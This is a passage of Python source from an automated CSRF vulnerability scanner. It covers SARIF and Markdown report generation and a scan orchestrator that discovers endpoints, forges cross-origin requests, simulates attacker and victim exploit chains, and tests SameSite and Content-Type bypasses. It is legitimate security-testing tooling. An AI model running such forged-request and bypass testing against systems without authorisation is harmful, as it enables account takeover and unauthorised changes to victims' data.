         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "CWE-352"]}},
        {"id": "CSRF003", "name": "JSONCSRFVector",
         "shortDescription": {"text": "JSON API endpoint vulnerable to CSRF"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "api", "CWE-352"]}},
        {"id": "CSRF004", "name": "LoginCSRF",
         "shortDescription": {"text": "Login form lacks CSRF protection (account takeover risk)"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "authentication", "CWE-352"]}},
        {"id": "CSRF005", "name": "MultistepWorkflowGap",
         "shortDescription": {"text": "CSRF protection gap in multi-step workflow"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "workflow", "CWE-352"]}},
        {"id": "CSRF006", "name": "NullOriginAccepted",
         "shortDescription": {"text": "Server accepts Origin: null (sandboxed iframe attack)"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "origin", "CWE-352"]}},
        {"id": "CSRF007", "name": "ContentTypeBypass",
         "shortDescription": {"text": "CSRF protection bypassed via Content-Type manipulation"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "content-type", "CWE-352"]}},
        {"id": "CSRF008", "name": "WeakOriginCheck",
         "shortDescription": {"text": "Origin/Referer validation is weak or inconsistent"},
         "helpUri": "https://owasp.org/www-community/attacks/csrf",
         "properties": {"tags": ["security", "csrf", "origin", "CWE-352"]}},
    ]

    _FINDING_TO_RULE: Dict[str, str] = {
        "MISSING_CSRF_TOKEN":    "CSRF001",
        "WEAK_TOKEN_VALIDATION": "CSRF002",
        "JSON_CSRF_VECTOR":      "CSRF003",
        "LOGIN_CSRF":            "CSRF004",
        "MULTISTEP_CSRF_GAP":    "CSRF005",
        "NULL_ORIGIN_ACCEPTED":  "CSRF006",
        "CONTENT_TYPE_BYPASS":   "CSRF007",
        "WEAK_ORIGIN_CHECK":     "CSRF008",
    }

    _SEVERITY_LEVEL: Dict[str, str] = {
        "CRITICAL": "error", "HIGH": "error",
        "MEDIUM":   "warning", "LOW": "note",
    }

    def generate_sarif(
        self, findings: List["HandoffFinding"],
        scan_id: str, target: str,
    ) -> Dict:
        """Generate SARIF 2.1.0 compliant output."""
        results = []
        for f in findings:
            rule_id = self._FINDING_TO_RULE.get(f.finding_type, "CSRF001")
            level   = self._SEVERITY_LEVEL.get(f.severity, "warning")
            cvss    = self._CVSS_MAP.get(f.finding_type, "")
            results.append({
                "ruleId":  rule_id,
                "level":   level,
                "message": {"text": f"{f.finding_type}: {f.description[:200]}"},
                "locations": [{
                    "physicalLocation": {
                        "address": {
                            "relativeUrl": urlparse(f.endpoint_url).path,
                            "offsetInParent": 0,
                        },
                        "region": {"startLine": 1},
                    },
                }],
                "properties": {
                    "precision":          "high" if f.verification_grade == "CONFIRMED" else "medium",
                    "confidence":         f.reproduction_confidence,
                    "technique":          f.technique,
                    "verification_grade": f.verification_grade,
                    "cvss_vector":        cvss,
                    "curl_poc":           f.curl_poc[:300],
                },
            })

        return {
            "version": "2.1.0",
            "$schema": "https://raw.githubusercontent.com/oasis-tcs/sarif-spec/master/Schemata/sarif-schema-2.1.0.json",
            "runs": [{
                "tool": {
                    "driver": {
                        "name":           "CSRFAgent",
                        "version":        "2.0",
                        "informationUri": "https://github.com/CSRF-Agent/CSRFAgent",
                        "rules":          self._SARIF_RULES,
                    },
                },
                "results":          results,
                "automationDetails": {"id": f"csrf-scan/{scan_id}"},
                "properties":       {"target": target, "scan_id": scan_id},
            }],
        }

    def generate_markdown(
        self,
        findings:     List["HandoffFinding"],
        chains:       List,
        correlations: List[Dict],
        scan_meta:    Dict,
        framework_profile: Optional[FrameworkProfile] = None,
        token_rotation: Optional[TokenRotationPolicy] = None,
        token_scope:    Optional[TokenScope]    = None,
    ) -> str:
        """Generate comprehensive Markdown executive report."""
        confirmed = [f for f in findings if f.verification_grade == "CONFIRMED"]
        probable  = [f for f in findings if f.verification_grade == "PROBABLE"]
        crits     = [f for f in findings if f.severity == "CRITICAL"]
        highs     = [f for f in findings if f.severity == "HIGH"]
        exp_chains= [c for c in chains if c.exploited] if chains else []

        risk_score = self._calc_risk(confirmed, correlations, exp_chains)
        risk_level = ("CRITICAL" if risk_score >= 80 else
                      "HIGH"     if risk_score >= 60 else
                      "MEDIUM"   if risk_score >= 40 else "LOW")

        lines = [
            f"# CSRFAgent v2.0 — Security Assessment Report",
            f"",
            f"> **Generated:** {now_iso()}  ",
            f"> **Target:** `{scan_meta.get('target','')}` | **Scan ID:** `{scan_meta.get('scan_id','')}`",
            f"",
            f"---",
            f"",
            f"## Executive Summary",
            f"",
            f"| Metric | Value |",
            f"|--------|-------|",
            f"| **Overall Risk Score** | `{risk_score}/100` — **{risk_level}** |",
            f"| Confirmed Vulnerabilities | {len(confirmed)} |",
            f"| Probable Vulnerabilities | {len(probable)} |",
            f"| CRITICAL / HIGH | {len(crits)} / {len(highs)} |",
            f"| Confirmed Exploit Chains | {len(exp_chains)} |",
            f"| Cross-Endpoint Correlations | {len(correlations)} |",
            f"| Framework Detected | {scan_meta.get('framework','unknown')} |",
            f"| Protection Model | `{scan_meta.get('protection_model','unknown')}` |",
            f"",
        ]

        # Framework intelligence (new in v2.0)
        if framework_profile and framework_profile.confidence > 0.5:
            lines += [
                f"### 🔍 Framework Intelligence (v2.0)",
                f"",
                f"- **Detected:** `{framework_profile.detected}` "
                f"(confidence: `{framework_profile.confidence:.0%}`)",
            ]
            if framework_profile.version_hint:
                lines.append(f"- **Version hint:** `{framework_profile.version_hint}`")
            if framework_profile.known_vulns:
                lines.append(f"- **Known vulnerabilities for this stack:**")
                for vuln in framework_profile.known_vulns[:3]:
                    lines.append(f"  - {vuln}")
            lines.append("")

        # Token analysis summary (new in v2.0)
        if token_rotation or token_scope:
            lines += [f"### 🔐 Token Security Analysis (v2.0)", f""]
            if token_rotation:
                rot_risk = {
                    TokenRotationPolicy.PER_REQUEST: "✅ Strong (per-request)",
                    TokenRotationPolicy.PER_SESSION: "⚠️ Moderate (per-session)",
                    TokenRotationPolicy.ON_LOGIN:    "⚠️ Weak (on-login only)",
                    TokenRotationPolicy.STATIC:      "❌ Critical (static/never rotates)",
                }.get(token_rotation, "Unknown")
                lines.append(f"- **Token Rotation Policy:** {rot_risk}")
            if token_scope:
                scope_risk = {
                    TokenScope.PER_ACTION:   "✅ Best (per-action bound)",
                    TokenScope.PER_ENDPOINT: "✅ Good (per-endpoint)",
                    TokenScope.PER_SESSION:  "⚠️ Moderate (session-scoped)",
                    TokenScope.GLOBAL:       "❌ Critical (globally reusable)",
                }.get(token_scope, "Unknown")
                lines.append(f"- **Token Scope:** {scope_risk}")
            lines.append("")

        # Business impact
        impacts = self._business_impact(confirmed, correlations)
        lines += [f"### 💥 Business Impact", f"", *(f"- {i}" for i in impacts), f""]

        # Confirmed findings detail
        lines += [f"---", f"", f"## Confirmed Findings ({len(confirmed)})", f""]
        for i, f in enumerate(confirmed, 1):
            sev_icon = "🔴" if f.severity == "CRITICAL" else "🟠"
            cvss = self._CVSS_MAP.get(f.finding_type, "N/A")
            lines += [
                f"### {sev_icon} [{i}] {f.finding_type}",
                f"",
                f"| Field | Value |",
                f"|-------|-------|",
                f"| **Endpoint** | `{f.http_method} {f.endpoint_url}` |",
                f"| **Severity** | **{f.severity}** |",
                f"| **Confidence** | {f.reproduction_confidence}% |",
                f"| **Technique** | `{f.technique}` |",
                f"| **Verification** | `{f.verification_grade}` |",
                f"| **CVSS Vector** | `{cvss}` |",
                f"",
                f"**Description:** {f.description}",
                f"",
                f"**Proof of Concept:**",
                f"```bash",
                f"{f.curl_poc}",
                f"```",
                f"",
                f"**Attack Chain:**",
                *(f"{step}" for step in (f.attack_chain or
                  [f"1. Attacker crafts request to `{f.endpoint_url}`",
                   f"2. Victim visits attacker page while authenticated",
                   f"3. Request executes in victim's session context"])),
                f"",
                f"**Remediation:** {f.remediation}",
                f"",
            ]

        # Exploit chains (dual-role evidence)
        if exp_chains:
            lines += [f"---", f"", f"## Dual-Role Exploit Chains ({len(exp_chains)})", f""]
            for ch in exp_chains:
                lines += [
                    f"### ⚡ {ch.http_method} {ch.endpoint_url[:80]}",
                    f"",
                    f"- **Session ID (hashed):** `{ch.session_id}`",
                    f"- **CSRF Token:** `{ch.token_display}`",
                    f"- **State Change Delta:** `{ch.state_change_delta:.1%}`",
                    f"- **Hash Changed:** `{ch.hash_changed}`",
                    f"",
                    f"| Time | Role | Action | Status | Detail |",
                    f"|------|------|--------|--------|--------|",
                ]
                for ev in ch.timeline:
                    lines.append(
                        f"| `{ev.get('ts','')[-8:]}` | **{ev.get('role','')}** | "
                        f"{ev.get('action','')} | `{ev.get('status','')}` | "
                        f"{ev.get('detail','')[:70]} |")
                lines.append("")

        # Correlations
        if correlations:
            lines += [f"---", f"", f"## Cross-Endpoint Correlation Chains", f""]
            for c in correlations:
                sev = c.get("severity", "HIGH")
                icon = "🔴" if sev == "CRITICAL" else "🟠"
                lines += [
                    f"{icon} **{c.get('type','').replace('_', ' ').title()}** — {sev}",
                    f"",
                    f"> {c.get('description','')}",
                    f"",
                ]
                if c.get("attack_chain"):
                    for step in c["attack_chain"]:
                        lines.append(f"- {step}")
                    lines.append("")

        # Remediation guide
        lines += [f"---", f"", f"## Remediation Guide", f""]
        seen_types: Set[str] = set()
        for f in confirmed:
            if f.finding_type not in seen_types:
                seen_types.add(f.finding_type)
                priority = "🔴 CRITICAL" if f.severity in ("CRITICAL","HIGH") else "🟡 MEDIUM"
                lines += [
                    f"### {priority} — {f.finding_type}",
                    f"",
                    f"{f.remediation}",
                    f"",
                    f"**Affected endpoints:** "
                    f"{', '.join('`'+x.endpoint_url+'`' for x in confirmed if x.finding_type == f.finding_type)[:200]}",
                    f"",
                ]

        # Retest checklist
        lines += [f"---", f"", f"## Retest Checklist", f""]
        for f in confirmed:
            lines += [
                f"- [ ] `{f.finding_id}` — `{f.http_method} {f.endpoint_url}` "
                f"({f.finding_type}, {f.severity})",
            ]

        lines += [
            f"",
            f"---",
            f"",
            f"*Report generated by CSRFAgent v2.0 — Autonomous Adaptive CSRF Detection Engine*",
            f"*Authorized security testing only.*",
            f"",
        ]
        return "\n".join(lines)

    @staticmethod
    def _calc_risk(confirmed: List, correlations: List, chains: List) -> int:
        score  = min(len(confirmed) * 15, 60)
        score += min(len([c for c in correlations if c.get("severity") == "CRITICAL"]) * 10, 20)
        score += min(len(chains) * 20, 20)
        return min(score, 100)

    @staticmethod
    def _business_impact(confirmed: List, correlations: List) -> List[str]:
        impacts: List[str] = []
        types = {f.finding_type for f in confirmed}
        if "LOGIN_CSRF" in types:
            impacts.append("🔴 **Account Takeover**: Force victim into attacker-controlled session")
        if "MISSING_CSRF_TOKEN" in types or "WEAK_TOKEN_VALIDATION" in types:
            impacts.append("🔴 **Unauthorised State Changes**: Password/email/profile modification without consent")
        if "JSON_CSRF_VECTOR" in types:
            impacts.append("🟠 **API CSRF**: JSON endpoints accept forged cross-origin requests")
        if any(c.get("type") == "site_wide_csrf_missing" for c in correlations):
            impacts.append("🔴 **Site-Wide Exposure**: All state-changing operations vulnerable")
        if any(c.get("type") == "login_admin_ato_chain" for c in correlations):
            impacts.append("🔴 **Full ATO Chain**: Login CSRF + Admin action CSRF = total account control")
        if not impacts:
            impacts.append("CSRF vulnerabilities detected — scope depends on application functionality")
        return impacts

class ScanOrchestrator:
    """
    Coordinates all phases. ControlPlane governs adaptive decisions.
    Injection runs concurrent verification via ThreadPoolExecutor.
    Mirrors LDAPi's ScanOrchestrator architecture.
    """
    def __init__(self, cfg: ScanConfig):
        self._cfg        = cfg
        self._start      = datetime.now(timezone.utc)
        self._handoff    = ScanHandoff(
            scan_id=cfg.scan_id, target=cfg.target, timestamp_start=now_iso())
        # v2.0: Use AdaptiveBudgetManagerV2 for Mode D support + rollover
        self._budget     = AdaptiveBudgetManagerV2(cfg)
        self._client     = HTTPClient(cfg, self._budget)
        self._memory     = CSRFLearningMemory()
        self._logger     = ScanSessionLogger(cfg)
        self._serializer = HandoffSerializer(cfg)
        self._cp         = ControlPlaneIntelligence(cfg, self._client)
        self._correlator = CrossEndpointCorrelator()
        self._status     = StatusBoard(not cfg.no_status and not cfg.quiet)
        self._pipeline   = CSRFDetectionPipeline(cfg)
        self._fp_filter  = FalsePositiveFilter(self._client, self._pipeline, cfg)
        self._verifier   = ThreeStepVerifier(self._client, self._pipeline, cfg, self._budget)
        self._confirmator= ActionConfirmator(self._client, cfg)
        self._sig_count  = 0
        self._fp_count   = 0
        self._sig_lock   = threading.Lock()
        self._framework  = "generic"
        self._prot_model = ProtectionModel.UNKNOWN.value
        # v1 Enhancement engines
        self._victim_mgr     = VictimSessionManager(cfg, self._client)
        self._dual_role      = DualRoleEngine(self._victim_mgr, cfg)
        self._adaptive_ctrl  = AdaptiveScanController(self._budget, self._memory)
        self._enforcement:   List[TokenEnforcementValidator.ServerEnforcementResult] = []
        self._report_builder = ClientReportBuilder(cfg)
        # v2.0 Enhancement engines
        self._fw_engine      = FrameworkDetectionEngineV2(self._client, cfg)
        self._fw_profile:    Optional[FrameworkProfile] = None
        self._js_integrator  = JSMiningIntegrator(self._client, cfg)
        self._openapi_parser = OpenAPISpecParser(self._client, cfg)
        self._rotation_analyzer = TokenRotationAnalyzer(self._client, cfg)
        self._scope_analyzer    = TokenScopeAnalyzer(self._client, cfg)
        self._samesite_executor = SameSiteLaxBypassExecutor(self._client, cfg)
        self._exec_reporter     = ExecutiveReportGeneratorV2()
        self._token_rotation:   Optional[TokenRotationPolicy] = None
        self._token_scope:      Optional[TokenScope] = None
        self._lax_results:      List[Dict] = []
        # ── v3.0 Enhancement Engines ─────────────────────────────────────────
        self._three_session:    Optional[ThreeSessionOrchestrator]  = None
        self._depth_tester      = TokenValidationDepthTester(self._client, cfg)
        self._ct_bypass_tester  = ContentTypeBypassDetector(self._client, cfg)
        self._samesite_analyzer = SameSiteBypassAnalyzer(self._client, cfg)
        self._verdict_engine    = ForensicVerdictEngine()
        self._depth_cache: dict = {}   # url → TokenDepthResult (avoid re-testing same endpoint)

    # ── Main Entry Point ───────────────────────────────────────────────────

    def run(self) -> str:
        self.fallback_mode = False
        self._status.start()
        try:
            # Phase 0
            self._status.phase = "Intel"
            self._logger.log_phase("intelligence")
            phase_header(0, "Pre-flight Intelligence")
            self._phase0_intelligence()

            # Credential loading + victim session (Enhancement)
            self._status.phase = "VictimSession"
            credentials = SecureCredentialProvider.load(self._cfg)
            if credentials:
                phase_header(0, "Victim Session Setup")
                self._victim_mgr.establish(credentials)
            elif self._cfg.cookies:
                phase_header(0, "Pre-authenticated Cookie Setup")
                self._victim_mgr.establish({})

            if self._cfg.passive_validation_mode or (not self._victim_mgr.is_established and not self._cfg.victim_mode):
                self.fallback_mode = True
                info(f"[Fallback Mode] Active session NOT established or passive mode active — fallback_mode={self.fallback_mode}")

            # v3.0: Boot ThreeSessionOrchestrator (works with or without auth)
            # Even unauthenticated, the three-session architecture tests cross-origin behavior
            try:
                victim_cookies = (self._victim_mgr.victim_cookies
                                  if self._victim_mgr.is_established else {})
                self._three_session = ThreeSessionOrchestrator(self._cfg, victim_cookies)
                ok("v3.0 ThreeSessionOrchestrator ready "
                   f"(auth={'YES' if victim_cookies else 'NO'}, "
                   f"attacker-origin={self._cfg.attacker_origin})")
            except Exception as exc:
                warn(f"v3.0 ThreeSessionOrchestrator init failed: {exc}")

            # Phase 1
            self._status.phase = "Discovery"
            self._logger.log_phase("discovery")
            phase_header(1, "Endpoint Discovery")
            all_eps = self._phase1_discovery()
            info(f"[Discovery] Discovered {len(all_eps)} scannable endpoint(s)")
            if not all_eps:
                warn("No scannable endpoints found."); return self._finalize([])

            # Phase 2
            self._status.phase = "Baseline"
            self._logger.log_phase("baseline")
            phase_header(2, "Baseline Collection")
            baselines, auth_tested = self._phase2_baseline(all_eps)
            info(f"[Baseline] Successfully collected baselines for {len(baselines)}/{len(all_eps)} endpoint(s)")

            # Phase 3+4: Detection + Verification
            self._status.phase = "Detect"
            self._logger.log_phase("detection")
            phase_header(3, "CSRF Detection & Verification")
            info(f"[Detection] Entering active CSRF detection & verification pipeline on qualified endpoints")
            findings = self._phase34_detect_verify(all_eps, baselines)
            info(f"[Detection] Completed active CSRF detection & verification, produced {len(findings)} finding(s)")

            # Phase 5: Analysis
            self._status.phase = "Analysis"
            self._logger.log_phase("analysis")
            phase_header(5, "Cross-Endpoint Analysis")
            wf_findings = MultiStepWorkflowAnalyzer(self._client, self._cfg).analyze(all_eps, baselines)
            findings.extend(wf_findings)
            for f in findings: self._correlator.register(f)
            correlations = self._correlator.correlate()

            # Enhancement: Dual-role simulation on confirmed findings
            if self._victim_mgr.is_established or self._cfg.passive_validation_mode:
                phase_header(5, "Dual-Role Exploit Simulation")
                self._phase5b_dual_role(all_eps, baselines, findings)

            # Enhancement: Token enforcement validation
            phase_header(5, "Server-Side Enforcement Validation")
            self._phase5c_token_enforcement(all_eps, baselines)

            # Phase 6
            self._status.phase = "Report"
            self._logger.log_phase("reporting")
            return self._finalize(findings, correlations)
        finally:
            self._status.stop()

    # ── Phase 5b: Dual-Role Exploit Simulation ─────────────────────────────

    def _phase5b_dual_role(
        self,
        eps:      List[Endpoint],
        baselines: Dict[str, "CSRFBaseline"],
        findings:  List["HandoffFinding"],
    ) -> None:
        """
        For every CONFIRMED/PROBABLE finding, re-run the attack in dual-role mode:
        victim session established → attacker forges → state change confirmed.
        Produces irrefutable exploit chains for the client report.
        """
        confirmed_eps: Set[str] = {
            f.endpoint_url for f in findings
            if f.verification_grade in (
                VerificationGrade.CONFIRMED.value, VerificationGrade.PROBABLE.value)
        }
        targets = [ep for ep in eps if ep.url in confirmed_eps]
        if not targets:
            info("[DualRole] No confirmed endpoints for dual-role simulation")
            return

        if self._cfg.passive_validation_mode:
            info(f"[DualRole] [Passive Fallback] Generating conceptual exploit chains for {len(targets)} endpoint(s)")
            for ep in targets:
                ep_findings = [f for f in findings if f.endpoint_url == ep.url]
                technique   = ep_findings[0].technique if ep_findings else "heuristic_no_csrf_token"
                
                for f in ep_findings:
                    if not f.evidence:
                        f.evidence = {}
                    f.evidence["dual_role_chain"] = {
                        "session_id":   "simulated_victim_session_context",
                        "exploited":    True,
                        "delta":        1.0,
                        "hash_changed": True,
                        "timeline_len": 4,
                        "timeline": [
                            "1. Attacker hosts conceptual exploit payload on attacker-origin page",
                            "2. Victim with active authenticated session visits attacker page",
                            f"3. Attacker payload triggers a cross-origin {ep.method} request to {ep.url} with forged parameters",
                            "4. Server processes request, modifying state without validating CSRF token"
                        ]
                    }
                self._logger.log_signal(
                    ep.url, f"conceptual_dual_role:{technique}",
                    ["PassiveExploitSimulator"], 85.0)
            return

        info(f"[DualRole] Simulating {len(targets)} endpoint(s) in victim/attacker mode")
        for ep in targets:
            baseline = baselines.get(ep.key)
            if not baseline:
                continue
            # Pick the highest-confidence technique from existing findings
            ep_findings = [f for f in findings if f.endpoint_url == ep.url]
            technique   = ep_findings[0].technique if ep_findings else "direct_forge"

            chain = self._dual_role.simulate(ep, baseline, technique)
            if chain:
                # Annotate matching findings with dual-role evidence
                for f in ep_findings:
                    if not f.evidence:
                        f.evidence = {}
                    f.evidence["dual_role_chain"] = {
                        "session_id":   chain.session_id,
                        "exploited":    chain.exploited,
                        "delta":        round(chain.state_change_delta, 4),
                        "hash_changed": chain.hash_changed,
                        "timeline_len": len(chain.timeline),
                    }
                self._logger.log_signal(
                    ep.url, f"dual_role:{technique}",
                    ["DualRoleEngine"], 100.0)

    # ── Phase 5c: Server-Side Enforcement Validation ──────────────────────

    def _phase5c_token_enforcement(
        self,
        eps:      List[Endpoint],
        baselines: Dict[str, "CSRFBaseline"],
    ) -> None:
        """
        For every state-changing endpoint, systematically verify whether the server
        actually enforces CSRF token validation and SameSite policy — not just their
        presence. Results feed directly into the client report.
        """
        validator  = TokenEnforcementValidator(self._client, self._cfg)
        state_eps  = [ep for ep in eps if ep.method.upper() in _STATE_CHANGE_METHODS]
        info(f"[Enforcement] Validating {len(state_eps)} state-changing endpoint(s)")

        for ep in state_eps:
            if not self._budget.acquire_token():
                break
            baseline = baselines.get(ep.key)
            if not baseline:
                continue
            result = validator.validate(ep, baseline)
            self._enforcement.append(result)

            if not result.token_enforced:
                warn(f"[Enforcement] Token NOT enforced on {ep.url[:55]}")
            if not result.samesite_enforced:
                warn(f"[Enforcement] SameSite NOT enforced on {ep.url[:55]}")
            if not result.origin_enforced:
                warn(f"[Enforcement] Origin check absent on {ep.url[:55]}")

    def _phase0_intelligence(self) -> None:
        # Liveness
        lv = TargetLivenessChecker(self._cfg).check()
        self._handoff.__dict__.update({
            "target_dns_ok": lv["dns_ok"], "target_live": lv["live"]})
        if not lv["live"] and not self._cfg.force_scan:
            err(f"Target unreachable ({lv['reason']}) — use --force-scan to override.")
            sys.exit(1)
        phase_summary_box("LIVENESS", [
            ("DNS OK",    color("YES — "+lv["ip"], C.BGREEN) if lv["dns_ok"] else color("FAILED",C.BRED)),
            ("HTTP",      color(str(lv["http_status"]), C.BGREEN) if lv["http_ok"] else color("FAIL",C.BRED)),
            ("Confidence",color(lv["confidence"].upper(), C.BGREEN if lv["confidence"]=="high" else C.BYELLOW)),
        ], col=C.BBLUE)

        # Framework detection — v2.0: enhanced multi-signal detection
        # Fix 3a: route through HTTPClient to honour budget/rate-limit accounting
        try:
            # Collect 3 responses for framework fingerprinting
            probe_responses = []
            for path in [self._cfg.target, self._cfg.target + "/login",
                         self._cfg.target + "/api"]:
                r = self._client.get(path)
                if r: probe_responses.append(r)

            # v2.0: FrameworkDetectionEngineV2 with confidence scoring + CVE catalog
            self._fw_profile = self._fw_engine.detect(probe_responses)
            fw = self._fw_profile.detected
            fw_conf = int(self._fw_profile.confidence * 100)
            self._framework  = fw
            self._cp.on_framework(fw)
            self._handoff.framework_detected = fw
            info(f"[v2] Framework: {fw} (confidence={fw_conf}%)")
            if self._fw_profile.version_hint:
                info(f"[v2] Version hint: {self._fw_profile.version_hint}")
            if self._fw_profile.known_vulns:
                info(f"[v2] CVEs for {fw}: {len(self._fw_profile.known_vulns)} known issues")
                for vuln in self._fw_profile.known_vulns[:2]:
                    vprint(f"     → {vuln}")

            # Protection model (use first successful response)
            resp = probe_responses[0] if probe_responses else None
            if resp:
                ti = _extract_tokens(resp)
                ci = _analyse_cookies(resp)
                pm, bypass_order = CSRFProtectionModelDetector.detect(resp, ti, ci)
                self._prot_model = pm
                self._cp.on_protection_model(pm)
                self._handoff.protection_model = pm
                info(f"CSRF Protection Model: {pm}")
                info(f"Bypass priority order: {bypass_order[:4]}")

                # v2.0: Mode selection with high_criticality support
                no_protection = (pm == ProtectionModel.NO_PROTECTION.value)
                auth_eps      = bool(ti.present or ci)
                self._budget.select_mode_v2(
                    ep_count=1,  # Will refine after discovery
                    auth_eps=auth_eps,
                    no_protection=no_protection,
                    high_critical=self._cfg.high_criticality,
                )
                info(f"[v2] Budget mode: {self._budget.mode.value} "
                     f"({'HIGH-CRITICAL' if self._cfg.high_criticality else 'standard'})")
        except Exception as exc:
            warn(f"Phase 0 probe error: {exc}")
            if self._cfg.verbose: import traceback; traceback.print_exc()

        # Jitter calibration
        jitter = NetworkJitterCalibrator(self._cfg).calibrate()
        info(f"Network jitter: {jitter:.3f}")

    # ── Phase 1: Discovery ─────────────────────────────────────────────────

    def _phase1_discovery(self) -> List[Endpoint]:
        if self._cfg.endpoints_file:
            eps = ExternalEndpointLoader(self._cfg).load()
            ok(f"External loader: {len(eps)} endpoint(s)")
            html = ""
        else:
            crawler = StaticCrawler(self._cfg, self._client)
            eps = crawler.crawl()
            html = getattr(crawler, "_last_html", "")  # preserved by patched crawler

        # SPA detection: if crawl yields very few endpoints or SPA markers detected,
        # run the SPADiscoveryEngine to mine JS bundles and probe OpenAPI specs.
        spa_detected = SPADiscoveryEngine.is_spa(html) if html else False
        form_eps     = [e for e in eps if e.source != "spa_discovery"]
        if spa_detected or len(form_eps) < 3:
            if spa_detected:
                warn("[SPA] SPA detected (no server-side forms) — activating JS/API discovery")
            else:
                warn("[SPA] Very few form-based endpoints — activating SPA/API discovery fallback")
            spa_engine = SPADiscoveryEngine(self._client, self._cfg)
            spa_eps    = spa_engine.discover(html or "", self._cfg.target)
            # Merge: SPA endpoints supplement form-discovered ones
            existing_keys = {e.key for e in eps}
            for ep in spa_eps:
                if ep.key not in existing_keys:
                    eps.append(ep)
                    existing_keys.add(ep.key)

        # v2.0: JavaScript API mining
        if self._cfg.js_mine and html:
            js_eps = self._js_integrator.mine_from_page(html, self._cfg.target)
            existing_keys = {e.key for e in eps}
            for ep in js_eps:
                if ep.key not in existing_keys:
                    eps.append(ep)
                    existing_keys.add(ep.key)

        # v2.0: OpenAPI/Swagger spec discovery
        oa_eps = self._openapi_parser.discover_and_load()
        if oa_eps:
            existing_keys = {e.key for e in eps}
            for ep in oa_eps:
                if ep.key not in existing_keys:
                    eps.append(ep)
                    existing_keys.add(ep.key)
            info(f"  [OpenAPI] Merged {len(oa_eps)} spec endpoints into scan scope")

        eps = EndpointNormalizer.normalize(eps)
        eps = EndpointNormalizer.label_workflows(eps)
        eps = EndpointNormalizer.rank(eps)

        # For SPAs / REST APIs: include GET endpoints only if they heuristically change state,
        # since REST GET calls can still have CSRF implications if state-changing
        if not self._cfg.force_scan:
            scannable = []
            for ep in eps:
                if ep.method.upper() in _STATE_CHANGE_METHODS or ep.is_auth_ep or ep.is_login_ep or ep.csrf_risk >= 20:
                    scannable.append(ep)
                elif ep.method.upper() == "GET" and is_state_changing_get(ep):
                    scannable.append(ep)
        else:
            scannable = eps

        self._handoff.endpoints_discovered = len(eps)
        phase_summary_box("DISCOVERY", [
            ("Total Found",     len(eps)),
            ("Scannable",       color(str(len(scannable)), C.BGREEN + C.BOLD)),
            ("SPA Mode",        color("YES" if spa_detected else "NO",
                                     C.BYELLOW if spa_detected else C.DIM)),
            ("Auth Endpoints",  sum(1 for e in scannable if e.is_auth_ep)),
            ("Login Endpoints", sum(1 for e in scannable if e.is_login_ep)),
            ("Workflow Steps",  sum(1 for e in scannable if e.workflow_id)),
        ], col=C.BMAGENTA)
        for ep in scannable[:12]:
            tprint(f"  {color('◈', C.BYELLOW)} {color(ep.method, C.BCYAN)} {color(ep.url[:65], C.BWHITE)} "
                   f"risk={ep.csrf_risk} {'[AUTH]' if ep.is_auth_ep else ''} {'[LOGIN]' if ep.is_login_ep else ''}")
        if len(scannable) > 12:
            tprint(f"  {color(f'  ... and {len(scannable)-12} more', C.DIM)}")
        return scannable

    # ── Phase 2: Baseline ──────────────────────────────────────────────────

    def _phase2_baseline(
        self, eps: List[Endpoint]
    ) -> Tuple[Dict[str, CSRFBaseline], bool]:
        auth_tested = False
        if self._cfg.auth_url and not self._cfg.passive_validation_mode:
            auth_tested = self._client.authenticate()

        auth_eps_found = any(e.is_auth_ep for e in eps)
        no_prot        = self._prot_model == ProtectionModel.NO_PROTECTION.value

        # v3.0: Pre-flight baseline allocation boost
        # Ensure tier0 (baseline) pool gets at least 5 requests per endpoint
        min_baseline_budget = min(len(eps) * 5, 120)
        # v2.0: Use v2 budget selection with Mode D support
        mode = self._budget.select_mode_v2(
            ep_count      = len(eps),
            auth_eps      = auth_eps_found,
            no_protection = no_prot,
            high_critical = self._cfg.high_criticality,
        )
        self._budget.initialize_v2(len(eps))
        self._handoff.budget_mode = mode.value
        ok(f"Budget mode: {mode.value}"
           f"{' [HIGH-CRITICAL]' if mode == BudgetMode.HIGH_CRITICAL else ''}"
           f" | Total: {self._budget.total} requests")

        collector = CSRFBaselineCollector(self._client, self._cfg)
        baselines: Dict[str, CSRFBaseline] = {}
        lock = threading.Lock()

        def _collect(ep: Endpoint) -> None:
            bl = collector.collect(ep)
            if bl:
                with lock: baselines[ep.key] = bl

        # v3.0: cap baseline threads at 2 to prevent budget race condition
        # More threads = requests burst simultaneously = many fail budget check
        _bl_threads = min(self._cfg.threads, 2)
        with ThreadPoolExecutor(max_workers=_bl_threads,
                                thread_name_prefix="baseline") as pool:
            futs = [pool.submit(_collect, ep) for ep in eps]
            for fut in as_completed(futs):
                try: fut.result()
                except Exception as exc: vprint(f"Baseline error: {exc}")

        # v2.0: Budget rollover — unused tier0/token budget → replay pool
        rolled = self._budget.rollover_unused()
        if rolled:
            info(f"[v2] Budget rollover: +{rolled} tokens moved to replay pool")

        # v2.0: Token rotation analysis on first auth endpoint with a token
        token_eps = [ep for ep in eps
                     if baselines.get(ep.key) and
                     baselines[ep.key].token_analysis and
                     baselines[ep.key].token_analysis.present]
        if token_eps:
            anchor_ep = token_eps[0]
            info(f"[v2] Analyzing token rotation policy on {anchor_ep.url[:55]}")
            policy, policy_detail = self._rotation_analyzer.detect_policy(anchor_ep)
            self._token_rotation = policy
            info(f"[v2] Token rotation: {policy.value} | "
                 f"entropy={policy_detail.get('avg_entropy', 0):.2f} | "
                 f"unique={policy_detail.get('unique_tokens', 0)}/{policy_detail.get('tokens_found', 0)}")

            # Entropy quality warning
            for issue_detail in policy_detail.get("entropy_detail", []):
                for issue in issue_detail.get("issues", []):
                    if "entropy" in issue or "predictable" in issue:
                        warn(f"[v2] Token quality issue: {issue}")

            # v2.0: Token scope analysis (if >2 endpoints with tokens)
            if len(token_eps) > 2 and self._cfg.token_scope_test:
                anchor_bl    = baselines[anchor_ep.key]
                anchor_token = anchor_bl.token_analysis.value if anchor_bl.token_analysis else ""
                if anchor_token:
                    info(f"[v2] Analyzing token scope across {len(token_eps[1:6])} endpoints")
